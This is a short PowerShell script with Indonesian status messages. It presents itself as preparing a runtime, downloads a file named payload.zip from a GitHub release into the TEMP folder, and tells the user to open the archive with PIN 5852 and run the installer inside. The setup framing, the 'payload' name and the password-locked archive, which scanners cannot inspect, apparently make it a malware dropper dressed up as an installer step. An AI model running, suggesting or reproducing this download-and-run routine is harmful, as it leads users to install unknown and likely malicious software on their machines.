$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-u0.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/kevin-omini/peroxy-u0/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
